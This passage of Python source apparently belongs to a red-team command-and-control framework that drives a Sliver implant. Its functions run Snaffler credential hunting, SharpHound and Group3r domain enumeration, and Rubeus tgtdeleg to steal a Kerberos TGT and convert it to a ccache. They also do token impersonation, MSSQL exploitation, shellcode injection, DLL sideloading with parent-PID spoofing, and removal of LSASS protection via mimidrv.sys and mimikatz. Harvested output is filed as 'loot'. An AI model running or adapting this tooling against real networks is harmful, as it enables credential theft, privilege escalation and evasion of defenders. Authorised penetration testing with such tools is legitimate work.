    "Black": "\033[90m",    # dim grey (black is invisible on dark bg)
    "Green": "\033[32m",
    "Yellow": "\033[33m",
    "Red": "\033[31m",
}
_SNAFF_COLOR_RE = re.compile(r"\{(Black|Green|Yellow|Red)\}")
# First real log line starts with [DOMAIN\user@host] timestamp
_SNAFF_LOG_RE = re.compile(r"^\[.+\] \d{4}-\d{2}-\d{2}")
# Regex-escape sequences Snaffler uses in matched content
_SNAFF_UNESCAPE_RE = re.compile(r"\\(.)")
_SNAFF_UNESCAPE_MAP = {
    "r": "\r", "n": "\n", "t": "\t", "\\": "\\",
}


def _snaff_unescape(text: str) -> str:
    """Unescape regex-escaped content from Snaffler matched snippets."""
    def _repl(m):
        ch = m.group(1)
        return _SNAFF_UNESCAPE_MAP.get(ch, ch)
    return _SNAFF_UNESCAPE_RE.sub(_repl, text)


def _format_snaffler_output(raw: str) -> str:
    """Clean up Snaffler output for display and loot storage.

    - Strips the ASCII art banner
    - Colours lines via ANSI codes based on {Color} tags
    - Unescapes and truncates matched-content on [File] lines
    """
    lines = raw.split("\n")
    out = []
    in_banner = True

    for line in lines:
        stripped = line.rstrip()

        # Skip leading banner lines until the first real log entry
        if in_banner:
            if _SNAFF_LOG_RE.match(stripped):
                in_banner = False
            else:
                continue

        # Detect and remove colour tag (save for later ANSI wrapping)
        color_match = _SNAFF_COLOR_RE.search(stripped)
        ansi = ""
        if color_match:
            ansi = _SNAFF_COLOR_MAP.get(color_match.group(1), "")
            stripped = stripped[:color_match.start()] + stripped[color_match.end():]

        # For [File] lines: unescape and truncate the matched-content tail
        if "[File]" in stripped:
            # Format: ... <rule>(\\path\to\file) matched_content
            # Find ">(" to locate the path, then ") " to find where content starts.
            gt_paren = stripped.find(">(")
            split_pos = -1
            if gt_paren != -1:
                # ") " marks end of path; ") \escaped" won't occur in UNC paths
                sp = stripped.find(") ", gt_paren)
                if sp != -1:
                    split_pos = sp
                elif stripped.endswith(")"):
                    # No content after path (e.g. cert files)
                    split_pos = len(stripped) - 1
            if split_pos != -1:
                prefix = stripped[:split_pos + 1]
                after = stripped[split_pos + 1:].strip()
                if after:
                    after = _snaff_unescape(after)
                    # Collapse \r\n to \n, strip, and take first few lines
                    after = after.replace("\r\n", "\n").replace("\r", "\n").strip()
                    preview_lines = after.split("\n")[:6]
                    preview = "\n    ".join(l.rstrip() for l in preview_lines)
                    if len(after.split("\n")) > 6:
                        preview += "\n    ..."
                    stripped = prefix + "\n    " + preview

        # Apply ANSI colour wrapping after processing
        if ansi:
            # Wrap each line so colour applies across multi-line entries
            coloured = []
            for part in stripped.split("\n"):
                coloured.append(ansi + part + "\033[0m")
            stripped = "\n".join(coloured)

        out.append(stripped)

    return "\n".join(out)


async def run_snaffler(op_id: str, session_id: str, params: dict):
    """Execute Snaffler .NET assembly for file share and credential hunting.

    Parameters (from action template):
        filepath: Path to Snaffler.exe assembly
        arguments: Arguments to pass to Snaffler (default: "-s")
    """
    op = BaseOperation(op_id, session_id, target_type=params.get("_target_type", "session"), action_id=params.get("_action_id"))
    session = await op.get_session()

    arguments = params.get("arguments", "-s").strip()
    filepath = params.get("filepath", "").strip()

    if not filepath:
        op.log("No Snaffler binary path provided", level="error")
        return

    assembly_path = Path(filepath)
    if not assembly_path.exists():
        op.log(f"Snaffler binary not found: {assembly_path}", level="error")
        return

    assembly_data = assembly_path.read_bytes()
    op.log(f"Loaded Snaffler: {assembly_path.name} ({len(assembly_data)} bytes)")

    proc_cfg = parse_process_params(params)
    ppid = await resolve_ppid(session, proc_cfg["ppid"])
    proc_args_str = " ".join(proc_cfg["process_args"])
    op.log_spoof(proc_cfg["process"], proc_args_str, proc_cfg["ppid"], ppid)

    op.log(f"[*] {fmt_assembly('snaffler', arguments, ppid, proc_cfg['process'], proc_cfg['process_args'])}")

    try:
        result = await execute_assembly_sacrificial(
            session,
            assembly_data,
            arguments=arguments,
            timeout=3600,
            process=proc_cfg["process"],
            ppid=ppid,
            process_args=proc_cfg["process_args"],
        )

        if result.Response and result.Response.Err:
            op.log(f"Snaffler error: {result.Response.Err}", level="error")
            return

        output = result.Output.decode("utf-8", errors="replace") if result.Output else ""
        if output.strip():
            formatted = _format_snaffler_output(output)
            local = save_loot_file(op.op_id, op.session_id, "snaffler_output.txt", formatted.encode())
            op.store_loot(
                "enumeration",
                "Snaffler Results",
                file_path=local,
                description=f"Snaffler {arguments} output",
                size_bytes=len(formatted),
            )
            op.log(f"Snaffler Results collected ({len(output)} bytes)")
            header = fmt_assembly("snaffler", arguments, ppid, proc_cfg["process"], proc_cfg["process_args"])
            display = formatted[:102400]
            if len(formatted) > 102400:
                display += f"\n\n[... truncated, {len(formatted):,} bytes total — see Results for full output]"
            op.log_output(display, header=header)
        else:
            op.log("Snaffler executed (no output)")
    except Exception as e:
        op.log(f"Snaffler failed: {e}", level="error")


async def run_group3r(op_id: str, session_id: str, params: dict):
    """Execute Group3r .NET assembly for Group Policy enumeration.

    Parameters (from action template):
        filepath: Path to Group3r.exe assembly
        arguments: Arguments to pass to Group3r (default: "-s -w -a 3")
    """
    op = BaseOperation(op_id, session_id, target_type=params.get("_target_type", "session"), action_id=params.get("_action_id"))
    session = await op.get_session()

    arguments = params.get("arguments", "-s -w -a 3").strip()
    filepath = params.get("filepath", "").strip()

    if not filepath:
        op.log("No Group3r binary path provided", level="error")
        return

    assembly_path = Path(filepath)
    if not assembly_path.exists():
        op.log(f"Group3r binary not found: {assembly_path}", level="error")
        return

    assembly_data = assembly_path.read_bytes()
    op.log(f"Loaded Group3r: {assembly_path.name} ({len(assembly_data)} bytes)")

    proc_cfg = parse_process_params(params)
    ppid = await resolve_ppid(session, proc_cfg["ppid"])
    proc_args_str = " ".join(proc_cfg["process_args"])
    op.log_spoof(proc_cfg["process"], proc_args_str, proc_cfg["ppid"], ppid)

    op.log(f"[*] {fmt_assembly('group3r', arguments, ppid, proc_cfg['process'], proc_cfg['process_args'])}")

    try:
        result = await execute_assembly_sacrificial(
            session,
            assembly_data,
            arguments=arguments,
            timeout=3600,
            process=proc_cfg["process"],
            ppid=ppid,
            process_args=proc_cfg["process_args"],
        )

        if result.Response and result.Response.Err:
            op.log(f"Group3r error: {result.Response.Err}", level="error")
            return

        output = result.Output.decode("utf-8", errors="replace") if result.Output else ""
        if output.strip():
            local = save_loot_file(op.op_id, op.session_id, "group3r_output.txt", output.encode())
            op.store_loot(
                "enumeration",
                "Group3r Results",
                file_path=local,
                description=f"Group3r {arguments} output",
                size_bytes=len(output),
            )
            op.log(f"Group3r Results collected ({len(output)} bytes)")
            header = fmt_assembly("group3r", arguments, ppid, proc_cfg["process"], proc_cfg["process_args"])
            display = output[:102400]
            if len(output) > 102400:
                display += f"\n\n[... truncated, {len(output):,} bytes total — see Results for full output]"
            op.log_output(display, header=header)
        else:
            op.log("Group3r executed (no output)")
    except Exception as e:
        op.log(f"Group3r failed: {e}", level="error")


async def run_sharphound(op_id: str, session_id: str, params: dict):
    """Execute SharpHound .NET assembly for BloodHound collection.

    Runs SharpHound with output directed to C:\\Windows\\Tasks, then downloads
    the resulting zip and cleans up.

    Parameters (from action template):
        filepath: Path to SharpHound.exe assembly
        arguments: Arguments to pass (default: "-C all --searchforest")
    """
    import secrets
    import string

    op = BaseOperation(op_id, session_id, target_type=params.get("_target_type", "session"), action_id=params.get("_action_id"))
    session = await op.get_session()

    arguments = params.get("arguments", "-C all --searchforest").strip()
    filepath = params.get("filepath", "").strip()

    if not filepath:
        op.log("No SharpHound binary path provided", level="error")
        return

    assembly_path = Path(filepath)
    if not assembly_path.exists():
        op.log(f"SharpHound binary not found: {assembly_path}", level="error")
        return

    assembly_data = assembly_path.read_bytes()
    op.log(f"Loaded SharpHound: {assembly_path.name} ({len(assembly_data)} bytes)")

    proc_cfg = parse_process_params(params)
    ppid = await resolve_ppid(session, proc_cfg["ppid"])
    proc_args_str = " ".join(proc_cfg["process_args"])
    op.log_spoof(proc_cfg["process"], proc_args_str, proc_cfg["ppid"], ppid)

    # Generate a random zip filename to avoid collisions
    rand_name = "".join(secrets.choice(string.ascii_lowercase) for _ in range(8))
    output_dir = r"C:\Windows\Tasks"
    full_args = f'{arguments} --outputdirectory "{output_dir}" --zipfilename {rand_name}'

    op.log(f"[*] {fmt_assembly('sharphound', full_args, ppid, proc_cfg['process'], proc_cfg['process_args'])}")

    try:
        result = await execute_assembly_sacrificial(
            session,
            assembly_data,
            arguments=full_args,
            timeout=1200,
            process=proc_cfg["process"],
            ppid=ppid,
            process_args=proc_cfg["process_args"],
        )

        if result.Response and result.Response.Err:
            op.log(f"SharpHound error: {result.Response.Err}", level="error")
            return

        output = result.Output.decode("utf-8", errors="replace") if result.Output else ""
        if output.strip():
            op.log(f"SharpHound output:\n{output[:2000]}")
            header = fmt_assembly("sharphound", full_args, ppid, proc_cfg["process"], proc_cfg["process_args"])
            op.log_output(output[:102400], header=header)
        else:
            op.log("SharpHound produced no console output", level="warn")

    except Exception as e:
        op.log(f"SharpHound execution failed: {e}", level="error")
        return

    # SharpHound writes <timestamp>_<zipfilename>.zip to the output dir.
    # Find the zip by matching *_<rand_name>.zip via a directory listing.
    zip_pattern = f"_{rand_name}.zip"
    remote_zip = None

    try:
        ls_result = await session.ls(output_dir)
        if ls_result and ls_result.Files:
            for f in ls_result.Files:
                if f.Name.endswith(zip_pattern):
                    remote_zip = f"{output_dir}\\{f.Name}"
                    break
    except Exception as e:
        op.log(f"Failed to list {output_dir}: {e}", level="error")

    if not remote_zip:
        op.log(f"Could not find SharpHound zip matching *{zip_pattern} in {output_dir}", level="error")
        return

    # Download the zip
    try:
        op.log(f"[*] download -- {remote_zip}")
        dl = await session.download(remote_zip)
        raw = extract_download_data(dl)
        if raw:
            zip_name = remote_zip.rsplit("\\", 1)[-1]
            local = save_loot_file(op.op_id, op.session_id, zip_name, raw)
            op.store_loot(
                "collection",
                "SharpHound Collection",
                file_path=local,
                remote_path=remote_zip,
                description=f"SharpHound BloodHound collection ({full_args})",
                size_bytes=len(raw),
            )
            op.log(f"SharpHound zip downloaded ({len(raw):,} bytes)")
        else:
            op.log("SharpHound zip download returned empty data", level="error")
    except Exception as e:
        op.log(f"Failed to download {remote_zip}: {e}", level="error")

    # Clean up the zip from the target
    try:
        op.log(f"[*] rm -- {remote_zip}")
        await session.rm(remote_zip)
    except Exception:
        op.log(f"Could not clean up {remote_zip}", level="debug")


async def run_get_ticket(op_id: str, session_id: str, params: dict):
    """Request a delegation TGT via Rubeus tgtdeleg and convert to ccache.

    Runs Rubeus execute-assembly with tgtdeleg /nowrap, extracts the base64
    kirbi blob, converts it locally via ticketConverter.py, runs klist, and
    saves the final ccache to the engagement OUTDIR.

    Parameters (from action template):
        arguments: Rubeus arguments (default: "tgtdeleg /nowrap")
    """
    import subprocess
    import tempfile

    op = BaseOperation(op_id, session_id, target_type=params.get("_target_type", "session"), action_id=params.get("_action_id"))
    session = await op.get_session()

    arguments = params.get("arguments", "tgtdeleg /nowrap").strip()

    # Find Rubeus alias assembly
    from .bof import get_alias_path

    alias_path = get_alias_path("rubeus")
    if alias_path is None:
        op.log(
            "Rubeus not found -- install via: armory install rubeus",
            level="error",
        )
        return

    assembly_data = alias_path.read_bytes()
    op.log(f"Loaded Rubeus: {alias_path.name} ({len(assembly_data)} bytes)")

    proc_cfg = parse_process_params(params)
    ppid = await resolve_ppid(session, proc_cfg["ppid"])
    proc_args_str = " ".join(proc_cfg["process_args"])
    op.log_spoof(proc_cfg["process"], proc_args_str, proc_cfg["ppid"], ppid)

    op.log(f"[*] {fmt_assembly('rubeus', arguments, ppid, proc_cfg['process'], proc_cfg['process_args'])}")

    try:
        result = await execute_assembly_sacrificial(
            session,
            assembly_data,
            arguments=arguments,
            timeout=120,
            process=proc_cfg["process"],
            ppid=ppid,
            process_args=proc_cfg["process_args"],
        )

        if result.Response and result.Response.Err:
            op.log(f"Rubeus error: {result.Response.Err}", level="error")
            return

        output = result.Output.decode("utf-8", errors="replace") if result.Output else ""
        if not output.strip():
            op.log("Rubeus produced no output", level="error")
            return

        header = fmt_assembly("rubeus", arguments, ppid, proc_cfg["process"], proc_cfg["process_args"])
        op.log_output(output[:102400], header=header)

    except Exception as e:
        op.log(f"Rubeus execution failed: {e}", level="error")
        return

    # Extract base64 kirbi blob from output
    b64_blob = None
    lines = output.splitlines()
    capture = False
    b64_lines = []
    for line in lines:
        stripped = line.strip()
        if "base64(ticket.kirbi)" in line:
            capture = True
            continue
        if capture:
            if stripped:
                b64_lines.append(stripped)
            elif b64_lines:
                # Empty line after captured content means end of blob
                break

    if b64_lines:
        b64_blob = "".join(b64_lines)

    if not b64_blob:
        op.log("Could not extract base64 ticket from Rubeus output", level="error")
        return

    # Decode kirbi
    try:
        kirbi_data = base64.b64decode(b64_blob)
    except Exception as e:
        op.log(f"Failed to decode base64 ticket: {e}", level="error")
        return

    op.log(f"Extracted kirbi ticket ({len(kirbi_data)} bytes)")

    # Convert kirbi → ccache locally using ticketConverter.py
    with tempfile.TemporaryDirectory() as tmpdir:
        kirbi_path = Path(tmpdir) / "ticket.kirbi"
        ccache_path = Path(tmpdir) / "ticket.ccache"

        kirbi_path.write_bytes(kirbi_data)

        try:
            conv_result = subprocess.run(
                ["ticketConverter.py", str(kirbi_path), str(ccache_path)],
                capture_output=True, text=True, timeout=30,
            )
            if conv_result.returncode != 0:
                op.log(f"ticketConverter.py failed: {conv_result.stderr.strip()}", level="error")
                return
        except FileNotFoundError:
            op.log(
                "ticketConverter.py not found -- install impacket: pip install impacket",
                level="error",
            )
            return
        except Exception as e:
            op.log(f"ticketConverter.py error: {e}", level="error")
            return

        if not ccache_path.exists():
            op.log("ticketConverter.py did not produce a ccache file", level="error")
            return

        # Run klist on the ccache
        klist_output = ""
        try:
            klist_result = subprocess.run(
                ["klist", "-c", str(ccache_path)],
                capture_output=True, text=True, timeout=15,
            )
            klist_output = klist_result.stdout.strip()
        except Exception:
            op.log("klist not available, skipping ticket info display", level="debug")

        # Parse principal from klist output to build filename
        # Format: "Default principal: user@REALM"
        principal = None
        for line in klist_output.splitlines():
            if "Default principal:" in line:
                principal = line.split(":", 1)[1].strip()
                break

        if not principal:
            # Fallback: try parsing from Rubeus output "Authenticator etype" section
            # or just use a generic name
            principal = "ticket"

        # Determine final filename and destination directory
        ccache_filename = f"{principal}.ccache"
        ccache_data = ccache_path.read_bytes()

        # Resolve engagement OUTDIR
        from ..core.database import get_active_engagement_id, get_engagement_variables
        final_dir = None
        engagement_id = get_active_engagement_id()
        if engagement_id:
            eng_vars = get_engagement_variables(engagement_id)
            outdir = eng_vars.get("OUTDIR", "")
            if outdir:
                final_dir = Path(outdir)

        if final_dir:
            final_dir.mkdir(parents=True, exist_ok=True)
            final_path = final_dir / ccache_filename
            final_path.write_bytes(ccache_data)
        else:
            # Fallback to loot directory
            final_path = Path(save_loot_file(op.op_id, op.session_id, ccache_filename, ccache_data))

        op.log(f"Ticket saved: {final_path}")

        # Store as loot
        op.store_loot(
            "credential",
            f"Kerberos TGT ({principal})",
            file_path=str(final_path),
            description=f"Delegation TGT via Rubeus tgtdeleg",
            size_bytes=len(ccache_data),
        )

        # Set KRB5CCNAME engagement variable
        if engagement_id:
            from ..core.database import set_engagement_variable
            set_engagement_variable(engagement_id, "KRB5CCNAME", str(final_path))
            op.log(f"Set KRB5CCNAME={final_path}")

        # Build display output: klist info + final path
        display_parts = []
        if klist_output:
            display_parts.append(klist_output)
        display_parts.append(f"\nTicket: {final_path}")
        display = "\n".join(display_parts)
        op.log_output(display, header="klist / ticket info")


async def run_impersonate(op_id: str, session_id: str, params: dict):
    """Impersonate a user token on the target (Windows only).

    Uses Sliver's impersonate RPC to steal and apply a user's token
    to the current session. Subsequent commands run as the impersonated user.
    """
    op = BaseOperation(op_id, session_id, target_type=params.get("_target_type", "session"), action_id=params.get("_action_id"))
    session = await op.get_session()

    username = params.get("username", "").strip()
    if not username:
        op.log("No username provided", level="error")
        return

    op.log(f"[*] impersonate \"{username}\"")

    try:
        result = await session.impersonate(username)
        result = await _await_beacon_result(result)

        if result.Response and result.Response.Err:
            op.log(f"Impersonate failed: {result.Response.Err}", level="error")
            return

        op.log(f"Successfully impersonated {username}")
    except Exception as e:
        op.log(f"Impersonate failed: {e}", level="error")


async def run_mssqland(op_id: str, session_id: str, params: dict):
    """Execute MSSQLand .NET assembly for MSSQL enumeration and exploitation.

    Builds the MSSQLand CLI:
        /h:<target> /c:<auth> [/u:<user> /p:<pass> /d:<domain>] [/l:"<links>"] /a:<action> ["<action_args>"]
    """
    op = BaseOperation(op_id, session_id, target_type=params.get("_target_type", "session"), action_id=params.get("_action_id"))
    session = await op.get_session()

    filepath = params.get("filepath", "").strip()
    target = params.get("target", "").strip()
    auth_method = params.get("auth_method", "token").strip()
    auth_user = params.get("auth_user", "").strip()
    auth_password = params.get("auth_password", "").strip()
    auth_domain = params.get("auth_domain", "").strip()
    links = params.get("links", "").strip()
    action = params.get("mssql_action", "whoami").strip()
    action_args = params.get("action_args", "").strip()

    if not filepath:
        op.log("No MSSQLand binary path provided", level="error")
        return

    if not target:
        op.log("No target hostname provided", level="error")
        return

    assembly_path = Path(filepath)
    if not assembly_path.exists():
        op.log(f"MSSQLand binary not found: {assembly_path}", level="error")
        return

    assembly_data = assembly_path.read_bytes()
    op.log(f"Loaded MSSQLand: {assembly_path.name} ({len(assembly_data)} bytes)")

    # Check quiet flag
    def _is_checked(val):
        if isinstance(val, str):
            return val.lower() not in ("false", "0", "off", "")
        return bool(val)

    quiet = _is_checked(params.get("quiet", False))

    # Build MSSQLand argument string
    parts = [f"/h:{target}", f"/c:{auth_method}"]

    if auth_method in ("local", "entraid", "azure"):
        if auth_user:
            parts.append(f"/u:{auth_user}")
        if auth_password:
            parts.append(f"/p:{auth_password}")
    elif auth_method == "domain":
        if auth_user:
            parts.append(f"/u:{auth_user}")
        if auth_password:
            parts.append(f"/p:{auth_password}")
        if auth_domain:
            parts.append(f"/d:{auth_domain}")

    if quiet:
        parts.append("/s")

    debug = _is_checked(params.get("debug", False))
    if debug:
        parts.append("/debug")

    if links:
        parts.append(f'/l:"{links}"')

    if action == "other":
        other_action = params.get("other_action", "").strip()
        if not other_action:
            op.log("No custom action provided", level="error")
            return
        parts.append(f"/a:{other_action}")
    else:
        parts.append(f"/a:{action}")
        if action_args:
            parts.append(action_args)

    arguments = " ".join(parts)

    proc_cfg = parse_process_params(params)
    ppid = await resolve_ppid(session, proc_cfg["ppid"])
    proc_args_str = " ".join(proc_cfg["process_args"])
    op.log_spoof(proc_cfg["process"], proc_args_str, proc_cfg["ppid"], ppid)

    op.log(f"[*] {fmt_assembly('MSSQLand', arguments, ppid, proc_cfg['process'], proc_cfg['process_args'])}")

    try:
        result = await execute_assembly_sacrificial(
            session,
            assembly_data,
            arguments=arguments,
            timeout=600,
            process=proc_cfg["process"],
            ppid=ppid,
            process_args=proc_cfg["process_args"],
        )

        if result.Response and result.Response.Err:
            op.log(f"MSSQLand error: {result.Response.Err}", level="error")
            return

        output = result.Output.decode("utf-8", errors="replace") if result.Output else ""
        if output.strip():
            local = save_loot_file(op.op_id, op.session_id, "mssqland_output.txt", output.encode())
            op.store_loot(
                "enumeration",
                f"MSSQLand {action} — {target}",
                file_path=local,
                description=f"MSSQLand /h:{target} /a:{action}",
                size_bytes=len(output),
            )
            op.log(f"MSSQLand results collected ({len(output)} bytes)")
            header = fmt_assembly("MSSQLand", arguments, ppid, proc_cfg["process"], proc_cfg["process_args"])
            display = output[:102400]
            if len(output) > 102400:
                display += f"\n\n[... truncated, {len(output):,} bytes total — see Results for full output]"
            op.log_output(display, header=header)
        else:
            op.log("MSSQLand executed (no output)")
    except Exception as e:
        op.log(f"MSSQLand failed: {e}", level="error")


async def run_generic_assembly(op_id: str, session_id: str, params: dict):
    """Execute a .NET assembly from a local file path.

    Parameters (from action template):
        filepath: Local path to the .NET assembly
        arguments: Arguments to pass to the assembly
    """
    op = BaseOperation(op_id, session_id, target_type=params.get("_target_type", "session"), action_id=params.get("_action_id"))
    session = await op.get_session()

    filepath = params.get("filepath", "").strip()
    arguments = params.get("arguments", "").strip()

    if not filepath:
        op.log("No assembly path provided", level="error")
        return

    assembly_path = Path(filepath)
    if not assembly_path.exists():
        op.log(f"Assembly not found: {assembly_path}", level="error")
        return

    assembly_data = assembly_path.read_bytes()
    op.log(f"Loaded assembly: {assembly_path.name} ({len(assembly_data)} bytes)")

    proc_cfg = parse_process_params(params)
    ppid = await resolve_ppid(session, proc_cfg["ppid"])
    proc_args_str = " ".join(proc_cfg["process_args"])
    op.log_spoof(proc_cfg["process"], proc_args_str, proc_cfg["ppid"], ppid)

    asm_header = fmt_assembly(assembly_path.name, arguments, ppid, proc_cfg["process"], proc_cfg["process_args"])
    op.log(f"[*] {asm_header}")

    try:
        result = await execute_assembly_sacrificial(
            session,
            assembly_data,
            arguments=arguments,
            timeout=600,
            process=proc_cfg["process"],
            ppid=ppid,
            process_args=proc_cfg["process_args"],
        )

        if result.Response and result.Response.Err:
            op.log(f"execute-assembly error: {result.Response.Err}", level="error")
            return

        output = result.Output.decode("utf-8", errors="replace") if result.Output else ""
        if output.strip():
            local = save_loot_file(op.op_id, op.session_id, "assembly_output.txt", output.encode())
            op.store_loot(
                "execution",
                f"{assembly_path.name} Output",
                file_path=local,
                description=f"execute-assembly {assembly_path.name} {arguments}",
                size_bytes=len(output),
            )
            display = output[:102400]
            if len(output) > 102400:
                display += f"\n\n[... truncated, {len(output):,} bytes total — see Results for full output]"
            op.log_output(display, header=asm_header)
        else:
            op.log("Assembly executed (no output)")
    except Exception as e:
        op.log(f"execute-assembly failed: {e}", level="error")


async def run_generic_shellcode(op_id: str, session_id: str, params: dict):
    """Execute raw shellcode via execute-shellcode.

    Parameters (from action template):
        filepath: Local path to the shellcode binary
    """
    op = BaseOperation(op_id, session_id, target_type=params.get("_target_type", "session"), action_id=params.get("_action_id"))
    session = await op.get_session()

    filepath = params.get("filepath", "").strip()

    if not filepath:
        op.log("No shellcode path provided", level="error")
        return

    sc_path = Path(filepath)
    if not sc_path.exists():
        op.log(f"Shellcode file not found: {sc_path}", level="error")
        return

    shellcode_data = sc_path.read_bytes()
    op.log(f"Loaded shellcode: {sc_path.name} ({len(shellcode_data)} bytes)")

    sc_cfg = parse_shellcode_params(params)
    shellcode_pid = await resolve_shellcode_pid(session, sc_cfg["shellcode_pid"])
    op.log(f"Injection target: PID {shellcode_pid or 'self'}")

    op.log(f"[*] {fmt_shellcode(sc_path.name, shellcode_pid)}")

    try:
        await session.execute_shellcode(data=shellcode_data, rwx=False, pid=shellcode_pid)
        op.log("Shellcode executed (fire-and-forget, output not captured)")
    except Exception as e:
        op.log(f"execute-shellcode failed: {e}", level="error")


async def run_generic_execute(op_id: str, session_id: str, params: dict):
    """Execute a process with arguments using the execute method.

    Parameters (from action template):
        process: Process to execute (default: powershell.exe)
        arguments: Arguments string
    """
    op = BaseOperation(op_id, session_id, target_type=params.get("_target_type", "session"), action_id=params.get("_action_id"))
    session = await op.get_session()

    process = params.get("process", "powershell.exe").strip()
    arguments = params.get("arguments", "").strip()

    if not process:
        op.log("No process specified", level="error")
        return

    exec_cfg = parse_execute_params(params)
    ppid = await resolve_ppid(session, exec_cfg["ppid"])

    args = arguments.split() if arguments else []
    exec_header = fmt_execute(process, arguments, ppid)
    op.log(f"[*] {exec_header}")

    try:
        result = await execute_long(
            session,
            process,
            args,
            output=True,
            timeout=600,
            ppid=ppid,
        )

        stdout = result.Stdout.decode("utf-8", errors="replace") if result.Stdout else ""
        stderr = result.Stderr.decode("utf-8", errors="replace") if result.Stderr else ""

        combined = ""
        if stdout.strip():
            safe_name = process.replace("\\", "_").replace(".exe", "") + "_output.txt"
            local = save_loot_file(op.op_id, op.session_id, safe_name, stdout.encode())
            op.store_loot(
                "execution",
                f"{process} Output",
                file_path=local,
                description=f"execute {process} {arguments}",
                size_bytes=len(stdout),
            )
            combined = stdout[:102400]
            if len(stdout) > 102400:
                combined += f"\n\n[... truncated, {len(stdout):,} bytes total — see Results for full output]"
        if stderr.strip():
            combined += ("\n" if combined else "") + f"stderr: {stderr[:500]}"
        if combined:
            op.log_output(combined, header=exec_header)
        else:
            op.log("Executed (no output)")
    except Exception as e:
        op.log(f"execute failed: {e}", level="error")


async def run_generic_sideload(op_id: str, session_id: str, params: dict):
    """Sideload a shared library (DLL) in a sacrificial process.

    Parameters (from action template):
        filepath: Local path to the DLL
        arguments: Arguments to pass
        entry_point: DLL entry point function name
    """
    op = BaseOperation(op_id, session_id, target_type=params.get("_target_type", "session"), action_id=params.get("_action_id"))
    session = await op.get_session()

    filepath = params.get("filepath", "").strip()
    arguments = params.get("arguments", "").strip()
    entry_point = params.get("entry_point", "").strip()

    if not filepath:
        op.log("No DLL path provided", level="error")
        return

    dll_path = Path(filepath)
    if not dll_path.exists():
        op.log(f"DLL not found: {dll_path}", level="error")
        return

    dll_data = dll_path.read_bytes()
    op.log(f"Loaded DLL: {dll_path.name} ({len(dll_data)} bytes)")

    proc_cfg = parse_process_params(params)
    ppid = await resolve_ppid(session, proc_cfg["ppid"])
    proc_args_str = " ".join(proc_cfg["process_args"])
    op.log_spoof(proc_cfg["process"], proc_args_str, proc_cfg["ppid"], ppid)

    sideload_header = fmt_sideload(dll_path.name, arguments, ppid, proc_cfg["process"], proc_cfg["process_args"], entry_point)
    op.log(f"[*] {sideload_header}")

    try:
        result = await sideload_with_params(
            session,
            data=dll_data,
            process_name=proc_cfg["process"],
            arguments=arguments,
            entry_point=entry_point,
            ppid=ppid,
            process_args=proc_cfg["process_args"],
            timeout=600,
        )

        if result.Response and result.Response.Err:
            op.log(f"sideload error: {result.Response.Err}", level="error")
            return

        output = result.Result if result.Result else ""
        if output.strip():
            local = save_loot_file(op.op_id, op.session_id, "sideload_output.txt", output.encode("utf-8"))
            op.store_loot(
                "execution",
                f"{dll_path.name} Output",
                file_path=local,
                description=f"sideload {dll_path.name} {arguments}",
                size_bytes=len(output),
            )
            display = output[:102400]
            if len(output) > 102400:
                display += f"\n\n[... truncated, {len(output):,} bytes total — see Results for full output]"
            op.log_output(display, header=sideload_header)
        else:
            op.log("Sideload executed (no output)")
    except Exception as e:
        op.log(f"sideload failed: {e}", level="error")


async def run_disable_ppl(op_id: str, session_id: str, params: dict):
    """Disable LSA Protection (PPL) via mimidrv.sys + mimikatz.

    Two modes:
        extension — Upload mimidrv.sys, locate the mimikatz armory extension,
                    register + call it with driver load + PPL removal commands.
        manual   — Upload mimidrv.sys, create/start a kernel service via
                    sc.exe, then sideload mimikatz.exe to remove protection.

    Parameters (from action template):
        mode: "extension" or "manual"
        mimidrv_path: Local path to mimidrv.sys
        mimikatz_path: Local path to mimikatz.exe (manual mode only)
    """
    op = BaseOperation(op_id, session_id, target_type=params.get("_target_type", "session"), action_id=params.get("_action_id"))
    session = await op.get_session()

    mode = params.get("mode", "extension").strip()
    mimidrv_path = Path(params.get("mimidrv_path", "").strip())

    if not mimidrv_path or not mimidrv_path.exists():
        op.log(f"mimidrv.sys not found: {mimidrv_path}", level="error")
        return

    exec_cfg = parse_execute_params(params)
    ppid = await resolve_ppid(session, exec_cfg["ppid"])

    # Upload mimidrv.sys
    driver_data = mimidrv_path.read_bytes()
    remote_driver = r"C:\Windows\Tasks\mimidrv.sys"
    op.log(f"[*] upload -- {mimidrv_path.name} -> {remote_driver} ({len(driver_data)} bytes)")
    try:
        await upload_overwrite(session, remote_driver, driver_data)
    except Exception as e:
        op.log(f"Upload mimidrv.sys failed: {e}", level="error")
        return

    if mode == "manual":
        mimikatz_path = Path(params.get("mimikatz_path", "").strip())
        if not mimikatz_path or not mimikatz_path.exists():
            op.log(f"mimikatz.exe not found: {mimikatz_path}", level="error")
            return
        await _disable_ppl_manual(op, session, mimikatz_path, remote_driver, ppid, params)
    else:
        await _disable_ppl_extension(op, session, remote_driver, ppid, params)


async def _disable_ppl_extension(op, session, remote_driver, ppid, params):
    """Extension mode: locate mimikatz armory extension, register + call it."""
    import hashlib
    import json as _json
    from .bof import _find_extension_dir

    ext_dir = _find_extension_dir("mimikatz")
    if ext_dir is None:
        op.log(
            "mimikatz extension not found -- install via: armory install mimikatz",
            level="error",
        )
        return

    # Read extension.json to find the binary and entrypoint
    manifest = ext_dir / "extension.json"
    if not manifest.exists():
        op.log(f"extension.json not found in {ext_dir}", level="error")
        return

    meta = _json.loads(manifest.read_text())
    ext_files = meta.get("files", [])
    ext_bin = None
    for entry in ext_files:
        candidate = ext_dir / entry["path"]
        if candidate.exists():
            ext_bin = candidate
            break
    if ext_bin is None:
        op.log(f"mimikatz binary not found in {ext_dir}", level="error")
        return

    ext_data = ext_bin.read_bytes()
    ext_name = hashlib.sha256(ext_data).hexdigest()
    entrypoint = meta.get("entrypoint", "mimikatz")
    init = meta.get("init", "")
    op.log(f"Loaded mimikatz extension: {ext_bin.name} ({len(ext_data)} bytes)")

    # Register the extension on the implant
    try:
        extensions = await session.list_extensions()
        already = ext_name in list(extensions.Names)
    except Exception:
        already = False

    if not already:
        op.log("[*] Registering mimikatz extension on implant")
        await session.register_extension(name=ext_name, data=ext_data, goos="windows", init=init)

    mimi_args = (
        'privilege::debug '
        'token::elevate '
        '!+ '
        '!processprotect /process:lsass.exe /remove '
        'exit'
    )
    ext_header = f"call_extension -- mimikatz {mimi_args}"
    op.log(f"[*] {ext_header}")

    try:
        result = await session.call_extension(ext_name, entrypoint, mimi_args.encode("utf-8"))

        if result.Response and result.Response.Err:
            op.log(f"mimikatz error: {result.Response.Err}", level="error")
            return

        output = result.Output.decode("utf-8", errors="replace") if result.Output else ""
        if output.strip():
            local = save_loot_file(op.op_id, op.session_id, "disable_ppl_output.txt", output.encode())
            op.store_loot(
                "execution",
